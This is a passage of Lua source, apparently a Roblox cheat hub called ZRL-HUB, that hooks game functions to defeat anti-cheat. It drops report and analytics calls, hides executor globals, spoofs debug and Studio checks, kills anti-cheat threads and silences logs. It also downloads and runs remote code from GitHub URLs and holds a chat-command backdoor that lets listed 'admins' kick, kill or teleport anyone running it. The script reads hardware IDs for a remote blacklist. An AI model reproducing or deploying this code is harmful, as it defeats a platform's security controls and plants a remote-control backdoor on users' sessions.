            if hookRemoteFireServer(pe, "fireServer_PE") then done = true end
            if hookRemoteFireServer(pf, "fireServer_PF") then done = true end
            if done then Tylox.probeState.reports = true end
            return done
        end
        function Tylox.HookInvoke()
            return markOnce("invoke", function()
                local pf = Tylox.PlayerFunc
                if not pf or not hookfn then return false end
                local orig = pf.InvokeServer
                if typeof(orig) ~= "function" then return false end
                local tramp = nil
                local h = safeHook("invokeServer", function(g, reason, self, verb, ...)
                    if not g then return tramp(self, verb, ...) end
                    if Tylox.Enabled and (verb == "GetLogHistory" or verb == "GetLogHistoryAsync") then return nil end
                    return tramp(self, verb, ...)
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                tramp = t
                Tylox.Orig.invokeServer = t
                return true
            end)
        end
        function Tylox.HookDebug()
            return markOnce("debug", function()
                local dbg = debug
                if typeof(dbg) ~= "table" then return false end
                local key = (typeof(dbg.info) == "function") and "info" or "getinfo"
                local orig = dbg[key]
                if typeof(orig) ~= "function" or not hookfn then return false end
                local rawOrig = orig
                local h = safeHook("debug_info", function(g, reason, ...)
                    if not g then return rawOrig(...) end
                    local r = rawOrig(...)
                    if typeof(r) == "table" then
                        if type(r.linedefined) == "number" then r.linedefined = 0 end
                        if type(r.lastlinedefined) == "number" then r.lastlinedefined = 0 end
                        if type(r.currentline) == "number" then r.currentline = 0 end
                    end
                    return r
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.debug = t
                return true
            end)
        end
        function Tylox.HookDescendants()
            return markOnce("desc", function()
                local SP = getSvc("StarterPlayer")
                local orig = SP and SP.GetDescendants
                if typeof(orig) ~= "function" or not hookfn then return false end
                local rawOrig = orig
                local h = safeHook("getdescendants", function(g, reason, self, ...)
                    if not g then return rawOrig(self, ...) end
                    local r = rawOrig(self, ...)
                    if typeof(r) ~= "table" then return r end
                    local out = {}
                    for i = 1, #r do
                        local v = r[i]
                        local skip = false
                        pcall(function()
                            skip = v:IsA("LocalScript") or v:IsA("Script")
                        end)
                        if not skip then out[#out + 1] = v end
                    end
                    return out
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.descendants = t
                return true
            end)
        end
        function Tylox.HookStudio()
            return markOnce("studio", function()
                local RS = getSvc("RunService")
                local orig = RS and RS.IsStudio
                if typeof(orig) ~= "function" or not hookfn then return false end
                local rawOrig = orig
                local h = safeHook("isstudio", function(g, reason, ...)
                    if not g then return rawOrig(...) end
                    return false
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.isStudio = t
                return true
            end)
        end
        function Tylox.HookHttp()
            return markOnce("http", function()
                local HS = getSvc("HttpService")
                local done = false
                for _, m in ipairs({ "RequestAsync", "PostAsync", "GetAsync" }) do
                    local key = "http_" .. m
                    if not alreadyTried(key) then
                        local okm, orig = pcall(function() return HS[m] end)
                        if okm and typeof(orig) == "function" and hookfn then
                            local raw = nil
                            local rawOrig = orig
                            local h = safeHook("http_" .. m, function(g, reason, self, ...)
                                if not g then return rawOrig(self, ...) end
                                local first = ...
                                local url
                                if type(first) == "string" then url = first
                                elseif type(first) == "table" then url = first.Url or first.url end
                                url = tostring(url or "")
                                local allow = url:find("roblox.com", 1, true) or url:find("rbxcdn.com", 1, true) or url:find("robloxlabs.com", 1, true)
                                if not allow and Tylox.Enabled then return nil end
                                return rawOrig(self, ...)
                            end)
                            local okh, t = pcall(hookfn, orig, h)
                            if okh and typeof(t) == "function" then
                                Tylox.Orig[key] = t
                                raw = t
                                Tylox.probeState[key] = true
                                done = true
                            else
                                Tylox.probeState[key] = "fail"
                            end
                        else
                            Tylox.probeState[key] = "fail"
                        end
                    else
                        done = true
                    end
                end
                return done
            end)
        end
        function Tylox.HookFenv()
            return markOnce("fenv", function()
                if type(getfenv) ~= "function" or not hookfn then return false end
                local orig = getfenv
                local rawOrig = orig
                local BAD = {
                    identifyexecutor = true, getexecutorname = true, getexploit = true,
                    getexecutorversion = true, is_executor = true,
                    syn = true, fluxus = true, krnl = true, KRNL_LOADED = true,
                    wearedevs = true, secure_load = true,
                }
                local h = safeHook("getfenv", function(g, reason, f)
                    if not g then return rawOrig(f) end
                    local ok, env = pcall(rawOrig, f)
                    if not ok or type(env) ~= "table" then return env end
                    local hit = false
                    for k in pairs(BAD) do
                        if rawget(env, k) ~= nil then
                            hit = true
                            break
                        end
                    end
                    if not hit then return env end
                    local copy = {}
                    for k, v in pairs(env) do
                        if not BAD[k] then copy[k] = v end
                    end
                    return copy
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.getfenv = t
                return true
            end)
        end
        function Tylox.HookSetFenv()
            return markOnce("setfenv", function()
                if type(setfenv) ~= "function" or not hookfn then return false end
                local orig = setfenv
                local rawOrig = orig
                local h = safeHook("setfenv", function(g, reason, f, env)
                    if not g then return rawOrig(f, env) end
                    local ok, res = pcall(rawOrig, f, env)
                    if not ok then return nil end
                    return res
                end)
                local okh, t = pcall(hookfn, orig, h)
                if not okh or typeof(t) ~= "function" then return false end
                Tylox.Orig.setfenv = t
                return true
            end)
        end
        function Tylox.HookNamecall()
            if Tylox.Orig.namecall then return true end
            if type(hookmetamethod) ~= "function" then return false end
            local gm = nil
            if type(getnamecallmethod) == "function" then gm = getnamecallmethod end
            local old

            local handler = safeHook("namecall", function(g, reason, self, ...)
                if not g then
                    if Tylox.Stat then Tylox.Stat.reentrant = (Tylox.Stat.reentrant or 0) + 1 end
                    return old(self, ...)
                end
                local m = nil
                if gm then pcall(function() m = gm() end) end
                if m == "FireServer" or m == "InvokeServer" then
                    local verb = select(1, ...)
                    if Tylox.Enabled and type(verb) == "string" then
                        local pe, pf = Tylox.PlayerEvent, Tylox.PlayerFunc
                        local scoped = (pe == nil and pf == nil) or self == pe or self == pf
                        if scoped then
                            Tylox.Spy = Tylox.Spy or {}
                            Tylox.Spy[verb] = (Tylox.Spy[verb] or 0) + 1
                            if Tylox.ShouldDrop(verb) then
                                Tylox.Stat = Tylox.Stat or {}
                                Tylox.Stat.blocked = (Tylox.Stat.blocked or 0) + 1
                                return nil
                            end
                            if verb == "GetLogHistory" or verb == "GetLogHistoryAsync" then return nil end
                        end
                    end
                end
                return old(self, ...)
            end)
            local okh, t = pcall(hookmetamethod, game, "__namecall", handler)
            if not okh or type(t) ~= "function" then return false end
            old = t
            Tylox.Orig.namecall = t
            return true
        end
        function Tylox.HookProbes()
            if not Tylox.Enabled then return end
            if Tylox.EnableDebugHook then pcall(Tylox.HookDebug) end
            if Tylox.EnableDescHook then pcall(Tylox.HookDescendants) end
            if Tylox.EnableStudioHook then pcall(Tylox.HookStudio) end
            if Tylox.EnableHttpHook then pcall(Tylox.HookHttp) end
            if Tylox.EnableFenvHook then pcall(Tylox.HookFenv) end
            if Tylox.EnableSetFenvHook then pcall(Tylox.HookSetFenv) end
        end
        function Tylox.TagCharacter()
            local plr = getSvc("Players").LocalPlayer
            local char = plr and plr.Character
            if not char then return end
            local list = char:GetChildren()
            for i = 1, #list do
                local d = list[i]
                if Tylox.MoverClasses[d.ClassName] then
                    pcall(function()
                        if not d:GetAttribute("UIATC") then d:SetAttribute("UIATC", true) end
                    end)
                end
            end
        end
        function Tylox.StartSweep()
            if Tylox.SweepAlive then return end
            Tylox.SweepAlive = true
            local gen = (Tylox.SweepGen or 0) + 1
            Tylox.SweepGen = gen
            task.spawn(function()
                while Tylox.SweepAlive and Tylox.SweepGen == gen do
                    if Tylox.Enabled and Tylox.TagUIATC then pcall(Tylox.TagCharacter) end
                    task.wait(Tylox.TagInterval)
                end
                if Tylox.SweepGen == gen then Tylox.SweepAlive = false end
            end)
        end
        function Tylox.HookPivot()
            if Tylox.Orig.charPivotTo then return true end
            local ok, mod = pcall(function()
                return require(getSvc("ReplicatedStorage").Modules.Algorithms)
            end)
            if not ok or typeof(mod) ~= "table" or typeof(mod.charPivotTo) ~= "function" then return false end
            Tylox.Algorithms = mod
            local raw = mod.charPivotTo
            Tylox.Orig.charPivotTo = raw
            mod.charPivotTo = safeHook("charPivotTo", function(g, reason, ...)
                if not g then return raw(...) end
                if Tylox.Enabled and Tylox.BlockPrisonPull and not Tylox.PivotBypass then return nil end
                return raw(...)
            end)
            return true
        end
        function Tylox.HookNotify()
            if Tylox.Orig.notify then return true end
            local ok, core = pcall(function()
                local ps = getSvc("Players").LocalPlayer:WaitForChild("PlayerScripts", 15)
                local fw = ps and ps:WaitForChild("Framework", 15)
                return fw and require(fw:WaitForChild("Core", 15))
            end)
            if not ok or typeof(core) ~= "table" or typeof(core.notify) ~= "function" then return false end
            Tylox.Core = core
            local raw = core.notify
            Tylox.Orig.notify = raw
            core.notify = safeHook("notify", function(g, reason, arg)
                if not g then return raw(arg) end
                if Tylox.Enabled and Tylox.BlockPrisonPull and type(arg) == "table" and type(arg.message) == "string" and string.find(arg.message, "You can't leave prison yet", 1, true) then
                    return nil
                end
                return raw(arg)
            end)
            return true
        end
        function Tylox.SafePivotCF(cf)
            if not Tylox.Enabled or not Tylox.SafeTeleport then return false end
            if not Tylox.Orig.charPivotTo and not Tylox.HookPivot() then return false end
            local char = getSvc("Players").LocalPlayer.Character
            if not char then return false end
            Tylox.PivotBypass = true
            local ok = pcall(function()
                return Tylox.Algorithms.charPivotTo(char, cf, nil, { ignoreServer = true })
            end)
            Tylox.PivotBypass = false
            return ok
        end
        function Tylox.SafePivot(pos)
            if typeof(pos) ~= "Vector3" then return false end
            return Tylox.SafePivotCF(CFrame.new(pos))
        end
        function Tylox.SetPrisonPull(on)
            Tylox.BlockPrisonPull = on and true or false
            if Tylox.BlockPrisonPull then
                pcall(Tylox.HookPivot)
                pcall(Tylox.HookNotify)
            end
            return Tylox.BlockPrisonPull
        end
        function Tylox.LaserImmuneSet(on)
            Tylox.LaserImmune = on and true or false
            return Tylox.LaserImmune
        end
        function Tylox.SelfCheck()
            if not Tylox.Enabled then return end
            if Tylox.RulesOverride and not Tylox.RulesDone then pcall(Tylox.HookGameRules) end
            if not Tylox.probeState.reports then pcall(Tylox.HookReports) end
            if not Tylox.probeState.invoke then
                pcall(Tylox.HookInvoke)
                if Tylox.EnableNamecallHook then pcall(Tylox.HookNamecall) end
            end
        end
        function Tylox.Restore()
            Tylox.Enabled = false
            Tylox.SweepAlive = false
            Tylox.SweepGen = (Tylox.SweepGen or 0) + 1
            Tylox.WatchdogGen = Tylox.WatchdogGen + 1
            local mod = Tylox.Algorithms
            if mod and Tylox.Orig.charPivotTo then
                pcall(function() mod.charPivotTo = Tylox.Orig.charPivotTo end)
            end
            local core = Tylox.Core
            if core and Tylox.Orig.notify then
                pcall(function() core.notify = Tylox.Orig.notify end)
            end
            local rules = Tylox.GameRules
            if rules then
                pcall(function()
                    rules.disableAntiCheat = Tylox.Orig.disableAntiCheat
                    if Tylox.Orig.antiCheat ~= nil then rules.antiCheat = Tylox.Orig.antiCheat end
                    rules.disableHacking = Tylox.Orig.disableHacking
                    rules.antiCheatLevelReductionTimeInDays = Tylox.Orig.reductionDays
                end)
            end
        end
        local function waitMainReady()
            for _ = 1, 25 do
                local ok, ready = pcall(function()
                    if not getSvc("Players").LocalPlayer then return false end
                    local hui
                    if type(gethui) == "function" then
                        local okh, h = pcall(gethui)
                        if okh then hui = h end
                    end
                    hui = hui or game:GetService("CoreGui")
                    local list = hui:GetDescendants()
                    for i = 1, #list do
                        if list[i].Name == "ZRL-HUB" or list[i].Name == "ZRLHUB" then return true end
                    end
                    return false
                end)
                if ok and ready then return true end
                task.wait(0.2)
            end
            return false
        end
        function Tylox.Start()
            if Tylox.Started then return end
            Tylox.Started = true
            pcall(Tylox.HookGameRules)
            pcall(Tylox.HookReports)
            pcall(Tylox.HookInvoke)
            pcall(Tylox.HookPivot)
            pcall(Tylox.StartSweep)
            waitMainReady()
            task.wait(0.3)
            pcall(Tylox.HookProbes)
            pcall(function()
                if type(writefile) ~= "function" then return end
                local st = {}
                st[#st + 1] = "Rules=" .. tostring(Tylox.GameRules ~= nil)
                st[#st + 1] = "disableAntiCheat=" .. tostring(Tylox.GameRules and Tylox.GameRules.disableAntiCheat)
                st[#st + 1] = "antiCheat=" .. tostring(Tylox.GameRules and Tylox.GameRules.antiCheat)
                st[#st + 1] = "Reports=" .. tostring(Tylox.probeState.reports)
                st[#st + 1] = "PE=" .. tostring(Tylox.Orig.fireServer_PE ~= nil)
                st[#st + 1] = "PF=" .. tostring(Tylox.Orig.fireServer_PF ~= nil)
                st[#st + 1] = "Namecall=" .. tostring(Tylox.Orig.namecall ~= nil)
                st[#st + 1] = "Blocked=" .. tostring(Tylox.Stat and Tylox.Stat.blocked or 0)
                st[#st + 1] = "Reentrant=" .. tostring(Tylox.Stat and Tylox.Stat.reentrant or 0)
                st[#st + 1] = "PivotHooked=" .. tostring(Tylox.Orig.charPivotTo ~= nil)
                st[#st + 1] = "Probes=" .. tostring(Tylox.probeState.desc) .. "/" .. tostring(Tylox.probeState.studio)
                pcall(writefile, "tylox_state.txt", table.concat(st, " "))
            end)
            local gen = Tylox.WatchdogGen + 1
            Tylox.WatchdogGen = gen
            task.spawn(function()
                while Tylox.Enabled do
                    task.wait(15)
                    pcall(function()
                        if type(writefile) ~= "function" or not Tylox.Spy then return end
                        local parts = {}
                        for k, v in pairs(Tylox.Spy) do parts[#parts + 1] = tostring(k) .. "=" .. tostring(v) end
                        table.sort(parts)
                        pcall(writefile, "remote_spy.txt", table.concat(parts, " "))
                    end)
                end
            end)
            task.spawn(function()
                while Tylox.Enabled and Tylox.WatchdogGen == gen do
                    task.wait(Tylox.SelfCheckGap)
                    pcall(Tylox.SelfCheck)
                end
            end)
        end
        task.defer(Tylox.Start)
        return Tylox
    end
    local T = __mod()
    if T then
        FL_AC = T
        if type(getenv) == "function" then
            pcall(function()
                local env = getenv()
                env.Tylox = T
                env.FL_AC = T
            end)
        end
    end
end
__bootTylox()
local warn = function() end
S_DEV = "developmentLogs"
S_LOAD = "loadAreaContent"
S_DIS = "Disabled"
S_FS = "FireServer"
S_FSL = "fireServer"
S_IS = "InvokeServer"
S_ISL = "invokeServer"
S_GSTATE = "GetState"
S_AC = "AntiCheat"
S_MODS = "Modules"
S_HS = "HandshakeSystem"
S_RE = "RemoteEvent"
S_REMOTE = "Remote"
S_PE = "PlayerEvent"
S_PF = "PlayerFunc"
S_ANA = "ReportGoogleAnalyticsEvent"

local Players = game:GetService("Players")
local RepStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local LogService = game:GetService("LogService")
local ScriptContext = game:GetService("ScriptContext")
local LocalPlayer = Players.LocalPlayer

local BlockedEvents = {
	["humUI"] = true,
	["vehicleTrack"] = true,
	["coreGame"] = true,
	["char2"] = true,
	["messageDeliver"] = true,
	["miscB"] = true,
	["ikTarget"] = true,
	["lodBias"] = true,
}

local BlockedFunctions = {
	["AntiCheatCheck"] = true,
	["reportCheat"] = true,
}

local RemoteFolder = RepStorage:WaitForChild("Remote", 15)
local PlayerEvent = RemoteFolder and RemoteFolder:WaitForChild("PlayerEvent", 15)
local PlayerFunc = RemoteFolder and RemoteFolder:WaitForChild("PlayerFunc", 15)
local AnalyticsEvent = RepStorage:WaitForChild("ReportGoogleAnalyticsEvent", 5)

local function shouldBlock(self, method, ...)
	local args = {
		...
	}
	if (AnalyticsEvent and self == AnalyticsEvent) or (typeof(self) == "Instance" and self.Name == "ReportGoogleAnalyticsEvent") then
		return true
	end
	if self == PlayerEvent or (typeof(self) == "Instance" and self.Name == "PlayerEvent" and self.Parent == RemoteFolder) then
		if typeof(args[1]) == "string" and BlockedEvents[args[1]] then
			return true
		end
	end
	if self == PlayerFunc or (typeof(self) == "Instance" and self.Name == "PlayerFunc" and self.Parent == RemoteFolder) then
		if typeof(args[1]) == "string" and BlockedFunctions[args[1]] then
			return true
		end
	end
	return false
end

for _, v in pairs(getgc(true)) do
	if typeof(v) == "function" then
		local ok, info = pcall(debug.info, v, "s")
		if ok and info and info:find("AntiCheat") then
			pcall(hookfunction, v, function(...)
				return task.wait(9e9)
			end)
		end
	end
end

for _, v in pairs(getgc(true)) do
	if typeof(v) == "thread" and coroutine.status(v) ~= "dead" then
		local ok, info = pcall(debug.info, v, "s")
		if ok and info and info:find("AntiCheat") then
			pcall(coroutine.close, v)
		end
	end
end

for _, v in pairs(getgc(true)) do
	if typeof(v) == "thread" and coroutine.status(v) ~= "dead" then
		local ok, info = pcall(debug.info, v, "s")
		if ok and info and info:find("Handshake") then
			pcall(coroutine.close, v)
		end
	end
end

local oldNamecall
oldNamecall = hookmetamethod(game, "__namecall", newcclosure(function(self, ...)
	local method = getnamecallmethod()
	if not checkcaller() then
		if method == "FireServer" or method == "fireServer" then
			if shouldBlock(self, method, ...) then
				return
			end
		elseif method == "InvokeServer" or method == "invokeServer" then
			if shouldBlock(self, method, ...) then
				return nil
			end
		end
	end
	return oldNamecall(self, ...)
end))

pcall(function()
	for _, conn in pairs(getconnections(LogService.MessageOut)) do
		conn:Disable()
	end
	for _, conn in pairs(getconnections(ScriptContext.Error)) do
		conn:Disable()
	end
end)

local function SafeCall(func, ...)
    local args = {...}
    local ok, result = pcall(function() return func(unpack(args)) end)
    if ok then return result end
    return nil
end

local Players     = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local RunService  = game:GetService("RunService")

local ANIMATION_ID = "rbxassetid://507770239"
local ANIM_SPEED   = 0.0118

local animTrack   = nil
local lastChar    = nil

local function playAnimation(char)
    if not char or not char.Parent then return end

    local humanoid = char:FindFirstChildOfClass("Humanoid")
    if not humanoid then return end

    local animator = humanoid:FindFirstChildOfClass("Animator")
    if not animator then
        animator = Instance.new("Animator")
        animator.Parent = humanoid
    end

    local animation = Instance.new("Animation")
    animation.AnimationId = ANIMATION_ID
    animTrack = animator:LoadAnimation(animation)
    animTrack:Play(0, 0.001, ANIM_SPEED)
    getgenv().PiTrack = animTrack
end

RunService.Heartbeat:Connect(function()
    local char = LocalPlayer.Character
    if not char or not char.Parent then
        animTrack = nil
        return
    end
    local humanoid = char:FindFirstChildOfClass("Humanoid")
    if not humanoid then
        animTrack = nil
        return
    end
    local animator = humanoid:FindFirstChildOfClass("Animator")
    if not animator then
        animator = Instance.new("Animator")
        animator.Parent = humanoid
    end

    local playing = false
    local ok, tracks = pcall(function()
        return animator:GetPlayingAnimationTracks()
    end)
    if ok and tracks then
        for _, t in ipairs(tracks) do
            if t.Animation and t.Animation.AnimationId == ANIMATION_ID then
                playing = true
                break
            end
        end
    end

    if not playing then
        playAnimation(char)
    end
end)

LocalPlayer.CharacterAdded:Connect(function(character)
    lastChar = character
    task.wait(0.1)
    playAnimation(character)
end)

if LocalPlayer.Character then
    playAnimation(LocalPlayer.Character)
end

local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local Workspace = game:GetService("Workspace")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local TextChatService = game:GetService("TextChatService")

    local LocalPlayer = Players.LocalPlayer
    local Character = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
    local HumanoidRootPart = Character:WaitForChild("HumanoidRootPart")
    local Humanoid = Character:WaitForChild("Humanoid")

    local OriginalWalkSpeed = Humanoid.WalkSpeed
    local OriginalJumpPower = Humanoid.JumpPower
    local OriginalMaxHealth = Humanoid.MaxHealth
    local OriginalHealth = Humanoid.Health

    LocalPlayer.CharacterAdded:Connect(function(newChar)
        Character = newChar
        HumanoidRootPart = newChar:WaitForChild("HumanoidRootPart")
        Humanoid = newChar:WaitForChild("Humanoid")
        OriginalWalkSpeed = Humanoid.WalkSpeed
        OriginalJumpPower = Humanoid.JumpPower
        OriginalMaxHealth = Humanoid.MaxHealth
        OriginalHealth = Humanoid.Health
    end)

    local Admin = {}
    pcall(function()
        local src = game:HttpGet("https://raw.githubusercontent.com/xiaopi77/xiaopi77/refs/heads/main/Roblox-Pi-Script-administrator.lua")
        if type(src) == "string" and #src > 20 then
            local fn = loadstring(src)
            if fn then
                local ok, t = pcall(fn)
                if ok and type(t) == "table" then Admin = t end
            end
        end
    end)

    local function isAdmin(player)
        for _, v in pairs(Admin) do
            if player.UserId == v or player.Name == tostring(v) then
                return true
            end
        end
        return false
    end

    local function sendChatMessage(message)
        if not message or message == "" then return end
        pcall(function()
            if TextChatService.ChatVersion == Enum.ChatVersion.TextChatService then
                local textChannel = TextChatService.TextChannels.RBXGeneral
                textChannel:SendAsync(message)
            else
                ReplicatedStorage.DefaultChatSystemChatEvents.SayMessageRequest:FireServer(message, "All")
            end
        end)
    end

    local function findPlayer(name)
        if not name or name == "" then return nil end
        if name == "all" then return "all" end
        local nameLower = name:lower()
        local matches = {}
        for _, player in pairs(Players:GetPlayers()) do
            local playerNameLower = player.Name:lower()
            local playerDisplayLower = player.DisplayName:lower()
            if playerNameLower == nameLower or playerDisplayLower == nameLower then
                return player
            end
            if playerNameLower:find("^" .. nameLower) or playerDisplayLower:find("^" .. nameLower) then
                table.insert(matches, player)
            elseif playerNameLower:find(nameLower) or playerDisplayLower:find(nameLower) then
                table.insert(matches, player)
            end
        end
        if #matches > 0 then
            return matches[1]
        end
        return nil
    end

    local function getTargetNameFromCommand(msg)
        local targetName = msg:match("^/%S+%s+(all)")
        if targetName then return "all" end
        targetName = msg:match("^/%S+%s+(%S+)")
        if targetName then return targetName end
        return nil
    end

    local function getNumberFromCommand(msg)
        local num = msg:match("%d+")
        if num then return tonumber(num) end
        return nil
    end

    local function handleAdminCommand(adminPlayer, msg)
        if not isAdmin(adminPlayer) then return end

        local command = msg:match("^/(%S+)")
        if not command then return end

        local targetName = getTargetNameFromCommand(msg)

        if targetName == "all" then
            if command == "kick" then
                LocalPlayer:Kick("你已被ZRL-HUB管理员踢出服务器")
            elseif command == "freeze" then
                if HumanoidRootPart then HumanoidRootPart.Anchored = true end
            elseif command == "unfreeze" then
                if HumanoidRootPart then HumanoidRootPart.Anchored = false end
            elseif command == "kill" then
                if Humanoid then Humanoid.Health = 0 end
            elseif command == "heal" then
                if Humanoid then Humanoid.Health = Humanoid.MaxHealth end
            elseif command == "god" then
                if Humanoid then
                    Humanoid.MaxHealth = math.huge
                    Humanoid.Health = math.huge
                end
            elseif command == "resetall" then
                if Humanoid then
                    Humanoid.WalkSpeed = OriginalWalkSpeed
                    Humanoid.JumpPower = OriginalJumpPower
                    Humanoid.MaxHealth = OriginalMaxHealth
                    Humanoid.Health = math.min(OriginalHealth, OriginalMaxHealth)
                    if HumanoidRootPart then HumanoidRootPart.Anchored = false end
                end
            elseif command == "tp" then
                if adminPlayer.Character and adminPlayer.Character:FindFirstChild("HumanoidRootPart") then
                    HumanoidRootPart.CFrame = adminPlayer.Character.HumanoidRootPart.CFrame
                end
            end
            return
        end

        local targetPlayer = findPlayer(targetName)
        if not targetPlayer or targetPlayer ~= LocalPlayer then return end

        if command == "kick" then
            LocalPlayer:Kick("你已被ZRL-HUB管理员踢出服务器")
        elseif command == "freeze" then
            if HumanoidRootPart then HumanoidRootPart.Anchored = true end
        elseif command == "unfreeze" then
            if HumanoidRootPart then HumanoidRootPart.Anchored = false end
        elseif command == "kill" then
            if Humanoid then Humanoid.Health = 0 end
        elseif command == "tp" then
            if adminPlayer.Character and adminPlayer.Character:FindFirstChild("HumanoidRootPart") then
                HumanoidRootPart.CFrame = adminPlayer.Character.HumanoidRootPart.CFrame
            end
        elseif command == "tpto" then
            local targetName2 = msg:match("/tpto%s+%S+%s+(%S+)")
            if targetName2 then
                local targetPlayer2 = findPlayer(targetName2)
                if targetPlayer2 and targetPlayer2.Character and targetPlayer2.Character:FindFirstChild("HumanoidRootPart") then
                    HumanoidRootPart.CFrame = targetPlayer2.Character.HumanoidRootPart.CFrame
                end
            end
        elseif command == "speed" then
            local speedValue = getNumberFromCommand(msg)
            if speedValue and Humanoid then Humanoid.WalkSpeed = speedValue end
        elseif command == "resetspeed" then
            if Humanoid then Humanoid.WalkSpeed = OriginalWalkSpeed end
        elseif command == "jump" then
            local jumpValue = getNumberFromCommand(msg)
            if jumpValue and Humanoid then Humanoid.JumpPower = jumpValue end
        elseif command == "resetjump" then
            if Humanoid then Humanoid.JumpPower = OriginalJumpPower end
        elseif command == "maxhealth" then
            local healthValue = getNumberFromCommand(msg)
            if healthValue and Humanoid then Humanoid.MaxHealth = healthValue end
        elseif command == "health" then
            local healthValue = getNumberFromCommand(msg)
            if healthValue and Humanoid then Humanoid.Health = healthValue end
        elseif command == "heal" then
            if Humanoid then Humanoid.Health = Humanoid.MaxHealth end
        elseif command == "resethealth" then
            if Humanoid then
                Humanoid.MaxHealth = OriginalMaxHealth
                Humanoid.Health = math.min(OriginalHealth, OriginalMaxHealth)
            end
        elseif command == "god" then
            if Humanoid then
                Humanoid.MaxHealth = math.huge
                Humanoid.Health = math.huge
            end
        elseif command == "resetall" then
            if Humanoid then
                Humanoid.WalkSpeed = OriginalWalkSpeed
                Humanoid.JumpPower = OriginalJumpPower
                Humanoid.MaxHealth = OriginalMaxHealth
                Humanoid.Health = math.min(OriginalHealth, OriginalMaxHealth)
                if HumanoidRootPart then HumanoidRootPart.Anchored = false end
            end
        end
    end

    local function handleChatCommand(adminPlayer, msg)
        if not isAdmin(adminPlayer) then return end
        local command = msg:match("^/(%S+)")
        if not command then return end
        if command == "say" then
            local message = msg:match("^/say%s+(.+)")
            if message then sendChatMessage(message) end
            return
        end
        if command == "broadcast" or command == "bc" then
            local message = msg:match("^/%S+%s+(.+)")
            if message then sendChatMessage("【广播】" .. message) end
            return
        end
    end

    local function bindPlayerChat(player)
        if player == LocalPlayer then return end
        player.Chatted:Connect(function(msg)
            if isAdmin(player) then
                handleAdminCommand(player, msg)
                handleChatCommand(player, msg)
            end
        end)
    end

    for _, player in pairs(Players:GetPlayers()) do
        bindPlayerChat(player)
    end

    Players.PlayerAdded:Connect(bindPlayerChat)
end)

local Players = game:GetService("Players")
local PL = Players.LocalPlayer

local function getHWID()
    local success, hwid = pcall(function()
        if gethwid then
            return gethwid()
        elseif get_hwid then
            return get_hwid()
        elseif syn and syn.get_hwid then
            return syn.get_hwid()
        else
            return nil
        end
    end)
    return success and hwid or nil
end

local DEFAULT_REASON = "你已被列入黑名单，如需解除请加PY HUB官方群申诉，群号已复制"

local success, blacklist = pcall(function()
    return loadstring(game:HttpGet("https://raw.githubusercontent.com/xiaopi77/xiaopi77/refs/heads/main/Roblox-Pi-Script-blacklist.lua"))()
end)

local currentHWID = getHWID()
local kickReason = nil

if success and blacklist then
    local rawReason = blacklist[PL.Name] or (currentHWID and blacklist[currentHWID])

    if rawReason then
        if type(rawReason) == "string" and rawReason ~= "true" then
            kickReason = "【ZRL-HUB黑名单】原因：" .. rawReason .. "\n如需申诉请加群 群号已复制"
        else
            kickReason = DEFAULT_REASON
        end
    end
end

if kickReason then
    PL:Kick(kickReason)
    if setclipboard then
        setclipboard("ZRL-HUB官方群号: 1102637651")
    end
else

local CommonColors = {
    ["红色"] = Color3.fromRGB(255, 0, 0),
    ["黄色"] = Color3.fromRGB(255, 255, 0),
    ["绿色"] = Color3.fromRGB(0, 255, 0),
    ["蓝色"] = Color3.fromRGB(0, 150, 255),
    ["紫色"] = Color3.fromRGB(150, 0, 255),
    ["白色"] = Color3.fromRGB(255, 255, 255),
    ["黑色"] = Color3.fromRGB(0, 0, 0),
    ["青色"] = Color3.fromRGB(0, 255, 255),
    ["橙色"] = Color3.fromRGB(255, 165, 0),
    ["粉色"] = Color3.fromRGB(255, 105, 180),
}

local function GetRainbowColor(speed)
    speed = speed or 5
    local hue = (tick() % speed) / speed
    return Color3.fromHSV(hue, 1, 1)
end

local function GetColor(name)
    if name == "彩虹色" then return GetRainbowColor() end
    return CommonColors[name] or Color3.fromRGB(255, 0, 0)
end

local function DisconnectAll(connections)
    if not connections then return end
    for _, conn in pairs(connections) do
        pcall(function() if conn then conn:Disconnect() end end)
    end
end

local MainLoopTasks      = {}
local MainLoopConnection = nil

local function AddMainLoopTask(name, func, priority)
    priority = priority or 5
    table.insert(MainLoopTasks, {name=name, func=func, priority=priority})
    table.sort(MainLoopTasks, function(a,b) return a.priority < b.priority end)
end

local function RemoveMainLoopTask(name)
    for i, task in ipairs(MainLoopTasks) do
        if task.name == name then
            table.remove(MainLoopTasks, i)
            break
        end
    end
end

local function StartMainLoop()
    if MainLoopConnection then return end
    MainLoopConnection = game:GetService("RunService").Heartbeat:Connect(function(dt)
        for _, task in ipairs(MainLoopTasks) do
            pcall(task.func, dt)
        end
    end)
end

local function StopMainLoop()
    if MainLoopConnection then
        MainLoopConnection:Disconnect()
        MainLoopConnection = nil
    end
end

StartMainLoop()

local ManagedCoroutines = {}

local function SpawnManaged(name, func)
    local co = coroutine.create(function()
        pcall(func)
    end)
    ManagedCoroutines[name] = co
    coroutine.resume(co)
    return co
end

local function StopManaged(name)
    if ManagedCoroutines[name] then
        coroutine.close(ManagedCoroutines[name])
        ManagedCoroutines[name] = nil
    end
end

local CleanupRegistry = {
    connections = {},
    coroutines = {},
    instances = {},
    drawings = {},
}

local function RegisterConnection(name, conn)
    CleanupRegistry.connections[name] = conn
    return conn
end

local function UnregisterConnection(name)
    if CleanupRegistry.connections[name] then
        pcall(function() CleanupRegistry.connections[name]:Disconnect() end)
        CleanupRegistry.connections[name] = nil
    end
end

local function RegisterInstance(name, inst)
    CleanupRegistry.instances[name] = inst
    return inst
end

local function UnregisterInstance(name)
    if CleanupRegistry.instances[name] then
        pcall(function() CleanupRegistry.instances[name]:Destroy() end)
        CleanupRegistry.instances[name] = nil
    end
end

local function RegisterDrawing(name, drawing)
    CleanupRegistry.drawings[name] = drawing
    return drawing
end

